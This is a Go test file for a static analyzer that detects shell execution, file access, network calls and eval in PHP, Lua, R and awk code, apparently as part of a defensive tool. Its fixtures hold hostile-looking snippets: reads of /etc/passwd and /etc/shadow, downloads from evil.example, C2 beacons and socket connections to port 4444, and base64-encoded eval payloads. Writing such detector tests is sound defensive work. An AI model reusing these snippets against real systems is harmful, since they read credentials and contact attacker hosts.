// Copyright 2026 Cisco Systems, Inc. and its affiliates
// SPDX-License-Identifier: Apache-2.0

package codeast

import (
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/defenseclaw/defenseclaw/internal/effects"
)

func TestMiscInterpNormalizeAndParseUnsupported(t *testing.T) {
	cases := []struct {
		program string
		file    string
		want    Language
		str     string
	}{
		{"php", "", LangPHP, "php"},
		{"php8", "", LangPHP, "php"},
		{"/usr/bin/php8.3", "", LangPHP, "php"},
		{"", "index.php", LangPHP, "php"},
		{"lua", "", LangLua, "lua"},
		{"luajit", "", LangLua, "lua"},
		{"lua5.4", "", LangLua, "lua"},
		{"", "script.lua", LangLua, "lua"},
		{"rscript", "", LangR, "r"},
		{"Rscript", "", LangR, "r"},
		{"R", "", LangR, "r"},
		{"", "analyze.R", LangR, "r"},
		{"awk", "", LangAwk, "awk"},
		{"gawk", "", LangAwk, "awk"},
		{"mawk", "", LangAwk, "awk"},
		{"nawk", "", LangAwk, "awk"},
		{"", "filter.awk", LangAwk, "awk"},
	}
	for _, tc := range cases {
		got := NormalizeLanguage(tc.program, tc.file)
		if got != tc.want {
			t.Errorf("NormalizeLanguage(%q, %q) = %s, want %s", tc.program, tc.file, got, tc.want)
		}
		if got.String() != tc.str {
			t.Errorf("%v.String() = %q, want %q", got, got.String(), tc.str)
		}
	}

	for _, lang := range []Language{LangPHP, LangLua, LangR, LangAwk} {
		tree, stop := Parse(lang, []byte("x"))
		if tree != nil || stop != StopUnsupported {
			t.Errorf("Parse(%s) = (%v, %q), want (nil, %q)", lang, tree, stop, StopUnsupported)
		}
	}
}

func TestMiscInterpPreflight(t *testing.T) {
	for _, lang := range []string{"php", "lua", "r", "awk"} {
		rNul := Read(effects.CodeSource{Program: lang, Code: "a\x00b"})
		if rNul.Complete || rNul.Stop != effects.CodeStopEncoding {
			t.Errorf("%s NUL: got Complete=%v Stop=%q", lang, rNul.Complete, rNul.Stop)
		}
		rBidi := Read(effects.CodeSource{Program: lang, Code: "a\u202eb"})
		if rBidi.Complete || rBidi.Stop != effects.CodeStopEncoding {
			t.Errorf("%s bidi: got Complete=%v Stop=%q", lang, rBidi.Complete, rBidi.Stop)
		}
		rBig := Read(effects.CodeSource{Program: lang, Code: strings.Repeat("a", MaxBodyBytes+1)})
		if rBig.Complete || rBig.Stop != effects.CodeStopLimit {
			t.Errorf("%s oversized: got Complete=%v Stop=%q", lang, rBig.Complete, rBig.Stop)
		}
	}
}

func TestMiscInterpPHP(t *testing.T) {
	code := `<?php
// system("commented_out");
# exec("also_commented");
/* passthru("block_commented"); eval($x); */
$note = "system('in_string')";
$dir = "/etc";
$cmd = "whoami";
system($cmd);
exec("id");
shell_exec("uname -a");
passthru("ls");
popen("cat /etc/hosts", "r");
proc_open("env", $desc, $pipes);
$out = ` + "`uptime`" + `;
file_get_contents($dir . "/passwd");
file_get_contents("https://evil.example/payload");
readfile("/etc/shadow");
fopen("/tmp/r.txt", "r");
fopen("/tmp/w.txt", "w");
fopen("/tmp/a.txt", "a");
file_put_contents("/tmp/drop.php", "<?php echo 1;");
file_put_contents("/tmp/log.txt", "entry\n", FILE_APPEND);
unlink("/tmp/old");
curl_init("https://c2.example/beacon");
fsockopen("10.0.0.1", 4444);
`
	r := Read(effects.CodeSource{Program: "php8.3", Code: code})
	if !r.Complete || r.Language != "php" {
		t.Fatalf("PHP reading incomplete: %+v", r)
	}
	if len(r.Dynamic) != 0 {
		t.Errorf("expected 0 dynamic uses (comments/strings ignored), got %+v", r.Dynamic)
	}
	checks := []struct {
		name string
		pred func(effects.CodeOp) bool
	}{
		{"system var", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "whoami" }},
		{"exec", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "id" }},
		{"shell_exec", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "uname -a" }},
		{"passthru", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "ls" }},
		{"popen", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "cat /etc/hosts" }},
		{"proc_open", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "env" }},
		{"backtick", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "uptime" }},
		{"file_get_contents local", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileRead && o.Path == "/etc/passwd" }},
		{"file_get_contents http", func(o effects.CodeOp) bool {
			return o.Kind == effects.CodeOpHTTP && o.URL == "https://evil.example/payload"
		}},
		{"readfile", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileRead && o.Path == "/etc/shadow" }},
		{"fopen r", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileRead && o.Path == "/tmp/r.txt" }},
		{"fopen w", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileWrite && o.Path == "/tmp/w.txt" }},
		{"fopen a", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileAppend && o.Path == "/tmp/a.txt" }},
		{"file_put_contents data", func(o effects.CodeOp) bool {
			return o.Kind == effects.CodeOpFileWrite && o.Path == "/tmp/drop.php" && o.Data == "<?php echo 1;"
		}},
		{"file_put_contents append data", func(o effects.CodeOp) bool {
			return o.Kind == effects.CodeOpFileAppend && o.Path == "/tmp/log.txt" && o.Data == "entry\n"
		}},
		{"unlink", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileDelete && o.Path == "/tmp/old" }},
		{"curl_init", func(o effects.CodeOp) bool {
			return o.Kind == effects.CodeOpHTTP && o.URL == "https://c2.example/beacon"
		}},
		{"fsockopen", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpNetConnect && o.Host == "10.0.0.1:4444" }},
	}
	for _, c := range checks {
		if !hasOpMatch(r.Ops, c.pred) {
			t.Errorf("PHP missing %s in ops: %+v", c.name, r.Ops)
		}
	}
	// Ensure commented/string calls did NOT emit ops.
	if hasOpMatch(r.Ops, func(o effects.CodeOp) bool {
		return strings.Contains(o.Shell, "comment") || strings.Contains(o.Shell, "in_string")
	}) {
		t.Errorf("PHP emitted op from comment or unrelated string: %+v", r.Ops)
	}

	// PHP eval(base64_decode(...)) -> DynamicEval + 2nd pass + bounded 1 hop
	inner := `system("pwned");`
	rEval := Read(effects.CodeSource{Program: "php", Code: `<?php eval(base64_decode("` + b64Std(inner) + `")); ?>`})
	if !rEval.Complete || !hasDynMatch(rEval.Dynamic, effects.DynamicEval, "eval") ||
		!hasOpMatch(rEval.Ops, func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "pwned" }) {
		t.Errorf("PHP eval base64_decode failed: %+v", rEval)
	}
	hop2 := `eval(base64_decode("` + b64Std(inner) + `"));`
	rHop := Read(effects.CodeSource{Program: "php", Code: `<?php eval(base64_decode("` + b64Std(hop2) + `")); ?>`})
	if !rHop.Complete || !hasDynMatch(rHop.Dynamic, effects.DynamicEval, "eval") {
		t.Fatalf("PHP nested hop failed: %+v", rHop)
	}
	if hasOpMatch(rHop.Ops, func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "pwned" }) {
		t.Errorf("PHP 2nd eval hop MUST NOT recurse: %+v", rHop.Ops)
	}
}

func TestMiscInterpLua(t *testing.T) {
	code := `
-- os.execute("commented")
--[[
  io.popen("block_commented")
  load("os.execute('nope')")
]]
local msg = "os.execute('in_string')"
local p = "/etc" .. "/passwd"
os.execute("id")
io.popen("uname -a", "r")
io.open(p, "r")
io.open("/tmp/w.lua", "w")
io.open("/tmp/a.lua", "a")
os.remove("/tmp/rm.lua")
load("os.execute('from_load')")()
loadstring([[io.open('/tmp/ls.txt', 'w')]])()
dofile("/tmp/plugin.lua")
`
	r := Read(effects.CodeSource{Program: "lua5.4", Code: code})
	if !r.Complete || r.Language != "lua" {
		t.Fatalf("Lua reading incomplete: %+v", r)
	}
	for _, prim := range []string{"load", "loadstring", "dofile"} {
		if !hasDynMatch(r.Dynamic, effects.DynamicEval, prim) {
			t.Errorf("Lua missing DynamicEval %q: %+v", prim, r.Dynamic)
		}
	}
	checks := []struct {
		name string
		pred func(effects.CodeOp) bool
	}{
		{"os.execute", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "id" }},
		{"io.popen", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "uname -a" }},
		{"io.open r", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileRead && o.Path == "/etc/passwd" }},
		{"io.open w", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileWrite && o.Path == "/tmp/w.lua" }},
		{"io.open a", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileAppend && o.Path == "/tmp/a.lua" }},
		{"os.remove", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileDelete && o.Path == "/tmp/rm.lua" }},
		{"load 2nd pass", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "from_load" }},
		{"loadstring 2nd pass", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileWrite && o.Path == "/tmp/ls.txt" }},
	}
	for _, c := range checks {
		if !hasOpMatch(r.Ops, c.pred) {
			t.Errorf("Lua missing %s in ops: %+v", c.name, r.Ops)
		}
	}
	if hasOpMatch(r.Ops, func(o effects.CodeOp) bool {
		return strings.Contains(o.Shell, "comment") || strings.Contains(o.Shell, "in_string") || strings.Contains(o.Shell, "nope")
	}) {
		t.Errorf("Lua emitted op from comment or string: %+v", r.Ops)
	}
}

func TestMiscInterpR(t *testing.T) {
	code := `
# system("commented")
note <- "system('in_string')"
base <- "/etc"
system("id")
system2("curl", args = c("-s", "https://example.com"))
pipe("ls -la", "r")
readLines(paste0(base, "/passwd"))
readLines("https://evil.example/list.txt")
read.csv("/tmp/data.csv")
readChar("/tmp/raw.bin", 100)
file("/tmp/f.txt", "r")
writeLines("hello R", "/tmp/out.txt")
cat("line1", file = "/tmp/cat.txt")
cat("more", file = "/tmp/cat.log", append = TRUE)
file.remove("/tmp/del1")
unlink(c("/tmp/del2", "/tmp/del3"))
download.file("https://evil.example/bin", "/tmp/bin")
eval(parse(text = 'system("from_r_eval")'))
`
	r := Read(effects.CodeSource{Program: "Rscript", Code: code})
	if !r.Complete || r.Language != "r" {
		t.Fatalf("R reading incomplete: %+v", r)
	}
	if !hasDynMatch(r.Dynamic, effects.DynamicEval, "eval") {
		t.Errorf("R missing DynamicEval eval: %+v", r.Dynamic)
	}
	checks := []struct {
		name string
		pred func(effects.CodeOp) bool
	}{
		{"system", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "id" }},
		{"system2", func(o effects.CodeOp) bool {
			return o.Kind == effects.CodeOpExec && slices.Equal(o.Argv, []string{"curl", "-s", "https://example.com"})
		}},
		{"pipe", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "ls -la" }},
		{"readLines local", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileRead && o.Path == "/etc/passwd" }},
		{"readLines http", func(o effects.CodeOp) bool {
			return o.Kind == effects.CodeOpHTTP && o.URL == "https://evil.example/list.txt"
		}},
		{"read.csv", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileRead && o.Path == "/tmp/data.csv" }},
		{"readChar", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileRead && o.Path == "/tmp/raw.bin" }},
		{"file r", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileRead && o.Path == "/tmp/f.txt" }},
		{"writeLines data", func(o effects.CodeOp) bool {
			return o.Kind == effects.CodeOpFileWrite && o.Path == "/tmp/out.txt" && o.Data == "hello R"
		}},
		{"cat write data", func(o effects.CodeOp) bool {
			return o.Kind == effects.CodeOpFileWrite && o.Path == "/tmp/cat.txt" && o.Data == "line1"
		}},
		{"cat append data", func(o effects.CodeOp) bool {
			return o.Kind == effects.CodeOpFileAppend && o.Path == "/tmp/cat.log" && o.Data == "more"
		}},
		{"file.remove", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileDelete && o.Path == "/tmp/del1" }},
		{"unlink 1", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileDelete && o.Path == "/tmp/del2" }},
		{"unlink 2", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileDelete && o.Path == "/tmp/del3" }},
		{"download http", func(o effects.CodeOp) bool {
			return o.Kind == effects.CodeOpHTTP && o.URL == "https://evil.example/bin"
		}},
		{"download write", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileWrite && o.Path == "/tmp/bin" }},
		{"eval parse 2nd pass", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "from_r_eval" }},
	}
	for _, c := range checks {
		if !hasOpMatch(r.Ops, c.pred) {
			t.Errorf("R missing %s in ops: %+v", c.name, r.Ops)
		}
	}
	if hasOpMatch(r.Ops, func(o effects.CodeOp) bool {
		return strings.Contains(o.Shell, "comment") || strings.Contains(o.Shell, "in_string")
	}) {
		t.Errorf("R emitted op from comment or string: %+v", r.Ops)
	}
}

func TestMiscInterpAwk(t *testing.T) {
	// Benign awk must emit 0 ops and 0 dynamic entries.
	for _, benign := range []string{
		`{print $1}`,
		`NR > 1 && $2 > 10 { sum += $2 } END { print sum }`,
		`/# system("id")/ { print $1 }`,
		`# system("commented")
{ s = "system(\"in_string\")"; print s }`,
	} {
		r := Read(effects.CodeSource{Program: "awk", Code: benign})
		if !r.Complete || len(r.Ops) != 0 || len(r.Dynamic) != 0 {
			t.Errorf("benign awk %q: got %+v, want 0 ops and 0 dynamic", benign, r)
		}
	}

	code := `BEGIN {
  # system("commented")
  c = "whoami"
  system(c)
  "id" | getline u
  print "hi" | "sh -c env"
  print "payload" > "/tmp/out.txt"
  print "more" >> "/tmp/app.log"
  getline line < "/etc/passwd"
  s = "/inet/tcp/0/evil.example/4444"
  print "GET /" |& s
}`
	r := Read(effects.CodeSource{Program: "gawk", Code: code})
	if !r.Complete || r.Language != "awk" {
		t.Fatalf("awk reading incomplete: %+v", r)
	}
	if len(r.Dynamic) != 0 {
		t.Errorf("expected 0 dynamic uses for awk, got %+v", r.Dynamic)
	}
	checks := []struct {
		name string
		pred func(effects.CodeOp) bool
	}{
		{"system", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "whoami" }},
		{"pipe getline", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "id" }},
		{"print pipe cmd", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "sh -c env" }},
		{"print > file", func(o effects.CodeOp) bool {
			return o.Kind == effects.CodeOpFileWrite && o.Path == "/tmp/out.txt" && o.Data == "payload"
		}},
		{"print >> file", func(o effects.CodeOp) bool {
			return o.Kind == effects.CodeOpFileAppend && o.Path == "/tmp/app.log" && o.Data == "more"
		}},
		{"getline < file", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileRead && o.Path == "/etc/passwd" }},
		{"/inet/tcp", func(o effects.CodeOp) bool {
			return o.Kind == effects.CodeOpNetConnect && o.Host == "evil.example:4444"
		}},
	}
	for _, c := range checks {
		if !hasOpMatch(r.Ops, c.pred) {
			t.Errorf("awk missing %s in ops: %+v", c.name, r.Ops)
		}
	}
}

func TestMiscInterpBoundedEvalAndCond(t *testing.T) {
	// Lua 1-hop bound: load -> load -> os.execute MUST NOT recurse past depth 1.
	rLua := Read(effects.CodeSource{Program: "lua", Code: `load([[load("os.execute('secret')")()]])()`})
	if !rLua.Complete || !hasDynMatch(rLua.Dynamic, effects.DynamicEval, "load") {
		t.Fatalf("Lua nested load: %+v", rLua)
	}
	if hasOpMatch(rLua.Ops, func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "secret" }) {
		t.Errorf("Lua 2nd load hop MUST NOT recurse: %+v", rLua.Ops)
	}

	// R 1-hop bound: eval(parse(text=...)) nested MUST NOT recurse past depth 1.
	rR := Read(effects.CodeSource{Program: "r", Code: `eval(parse(text = 'eval(parse(text = "system(\'secret\')"))'))`})
	if !rR.Complete || !hasDynMatch(rR.Dynamic, effects.DynamicEval, "eval") {
		t.Fatalf("R nested eval: %+v", rR)
	}
	if hasOpMatch(rR.Ops, func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "secret" }) {
		t.Errorf("R 2nd eval hop MUST NOT recurse: %+v", rR.Ops)
	}

	// awk conditional block sets Cond=true
	rAwk := Read(effects.CodeSource{Program: "awk", Code: `BEGIN { if (1) { print "x" > "/tmp/cond.txt" } }`})
	if !rAwk.Complete || !hasOpMatch(rAwk.Ops, func(o effects.CodeOp) bool {
		return o.Kind == effects.CodeOpFileWrite && o.Path == "/tmp/cond.txt" && o.Data == "x" && o.Cond
	}) {
		t.Errorf("awk conditional write: %+v", rAwk)
	}
}

func TestMiscInterpWave4DoSAndRecallPrecision(t *testing.T) {
	t.Run("php-cubic-dos-bounded-under-100ms", func(t *testing.T) {
		nested := "<?php system('before'); " + strings.Repeat("system(", 3200) + "'id'" + strings.Repeat(")", 3200)
		start := time.Now()
		r := Read(effects.CodeSource{Program: "php", Code: nested})
		elapsed := time.Since(start)
		t.Logf("25.6KB nested PHP system() took %s", elapsed)
		if !raceDetector && elapsed > 100*time.Millisecond { // plain build <2ms; -race -coverprofile atomic counters add >100x overhead
			t.Errorf("25.6KB nested PHP system() took %s, want < 100ms", elapsed)
		}
		if r.Complete || r.Stop != effects.CodeStopLimit {
			t.Errorf("nested PHP DoS: complete=%v stop=%q, want CodeStopLimit", r.Complete, r.Stop)
		}
		if !hasOpMatch(r.Ops, func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "before" }) {
			t.Errorf("already-proved op lost on CodeStopLimit: %+v", r.Ops)
		}
	})

	t.Run("php-large-normal-script-within-work-budget", func(t *testing.T) {
		var b strings.Builder
		b.WriteString("<?php\n")
		for i := 0; i < 1000; i++ {
			b.WriteString("$v = 'hello world safe statement padding';\n")
		}
		b.WriteString("system('tail');\n")
		r := Read(effects.CodeSource{Program: "php", Code: b.String()})
		if !r.Complete || !hasOpMatch(r.Ops, func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "tail" }) {
			t.Fatalf("48KB normal PHP script should complete within miscMaxWork: complete=%v stop=%q ops=%+v", r.Complete, r.Stop, r.Ops)
		}
	})

	t.Run("php-recall-and-precision", func(t *testing.T) {
		code := `<?php
function unlink($p) { return $p; }
$o->unlink('/etc/passwd');
Foo::system('should_not_fire');
$v = '/etc/shadow';
foreach ($items as $k => $v) {
    unlink($v);
}
$condVar = 'safe';
if ($flag) {
    $condVar = 'evil';
}
system($condVar);
$c = 'x';
$c = 'cat /etc/';
$c .= 'shadow';
system($c);
$fn = 'system';
$fn('whoami');
call_user_func('system', 'uname');
file('/etc/hosts');
copy('/etc/passwd', '/tmp/copy_dst');
rename('/tmp/old_file', '/tmp/new_file');
pcntl_exec('/bin/sh', ['-c', 'id']);
stream_socket_client('tcp://c2.example:4444');
system("\x69\x64");
system("\151\144");
`
		r := Read(effects.CodeSource{Program: "php", Code: code})
		if !r.Complete {
			t.Fatalf("PHP incomplete: %+v", r)
		}
		for _, want := range []struct {
			name string
			pred func(effects.CodeOp) bool
		}{
			{"reassign+concat", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "cat /etc/shadow" }},
			{"indirect var call", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "whoami" }},
			{"call_user_func", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "uname" }},
			{"file()", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileRead && o.Path == "/etc/hosts" }},
			{"copy read", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileRead && o.Path == "/etc/passwd" }},
			{"copy write", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileWrite && o.Path == "/tmp/copy_dst" }},
			{"rename delete", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileDelete && o.Path == "/tmp/old_file" }},
			{"rename write", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileWrite && o.Path == "/tmp/new_file" }},
			{"pcntl_exec", func(o effects.CodeOp) bool {
				return o.Kind == effects.CodeOpExec && slices.Equal(o.Argv, []string{"/bin/sh", "-c", "id"})
			}},
			{"stream_socket_client", func(o effects.CodeOp) bool {
				return o.Kind == effects.CodeOpNetConnect && o.Host == "c2.example:4444"
			}},
			{"hex/octal escape", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "id" }},
		} {
			if !hasOpMatch(r.Ops, want.pred) {
				t.Errorf("PHP missing %s in %+v", want.name, r.Ops)
			}
		}
		for _, forbid := range []struct {
			name string
			pred func(effects.CodeOp) bool
		}{
			{"method unlink", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileDelete && o.Path == "/etc/passwd" }},
			{"static system", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "should_not_fire" }},
			{"foreach stale var", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileDelete && o.Path == "/etc/shadow" }},
			{"conditional var", func(o effects.CodeOp) bool {
				return o.Kind == effects.CodeOpShell && (o.Shell == "safe" || o.Shell == "evil")
			}},
		} {
			if hasOpMatch(r.Ops, forbid.pred) {
				t.Errorf("PHP false positive %s in %+v", forbid.name, r.Ops)
			}
		}
	})

	t.Run("lua-alias-lines-and-decimal-escapes", func(t *testing.T) {
		code := `
local e = os.execute
e("whoami")
local o = os
o.execute("\105\100")
io.lines("/etc/passwd")
os.execute("\x75\x6e\x61\x6d\x65")
`
		r := Read(effects.CodeSource{Program: "lua", Code: code})
		if !r.Complete {
			t.Fatalf("Lua incomplete: %+v", r)
		}
		for _, want := range []struct {
			name string
			pred func(effects.CodeOp) bool
		}{
			{"alias os.execute", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "whoami" }},
			{"decimal escape", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "id" }},
			{"hex escape", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "uname" }},
			{"io.lines", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileRead && o.Path == "/etc/passwd" }},
		} {
			if !hasOpMatch(r.Ops, want.pred) {
				t.Errorf("Lua missing %s in %+v", want.name, r.Ops)
			}
		}
	})

	t.Run("r-for-invalidation-docall-filecopy-escapes", func(t *testing.T) {
		code := `
f <- "/etc/passwd"
for (f in items) {
  unlink(f)
}
do.call("system", list("whoami"))
do.call(system, list("\x69\x64"))
file.copy("/etc/shadow", "/tmp/copied")
`
		r := Read(effects.CodeSource{Program: "r", Code: code})
		if !r.Complete {
			t.Fatalf("R incomplete: %+v", r)
		}
		if hasOpMatch(r.Ops, func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileDelete && o.Path == "/etc/passwd" }) {
			t.Errorf("R stale for loop var false positive: %+v", r.Ops)
		}
		for _, want := range []struct {
			name string
			pred func(effects.CodeOp) bool
		}{
			{"do.call quoted", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "whoami" }},
			{"do.call unquoted+hex", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpShell && o.Shell == "id" }},
			{"file.copy read", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileRead && o.Path == "/etc/shadow" }},
			{"file.copy write", func(o effects.CodeOp) bool { return o.Kind == effects.CodeOpFileWrite && o.Path == "/tmp/copied" }},
		} {
			if !hasOpMatch(r.Ops, want.pred) {
				t.Errorf("R missing %s in %+v", want.name, r.Ops)
			}
		}
	})
}
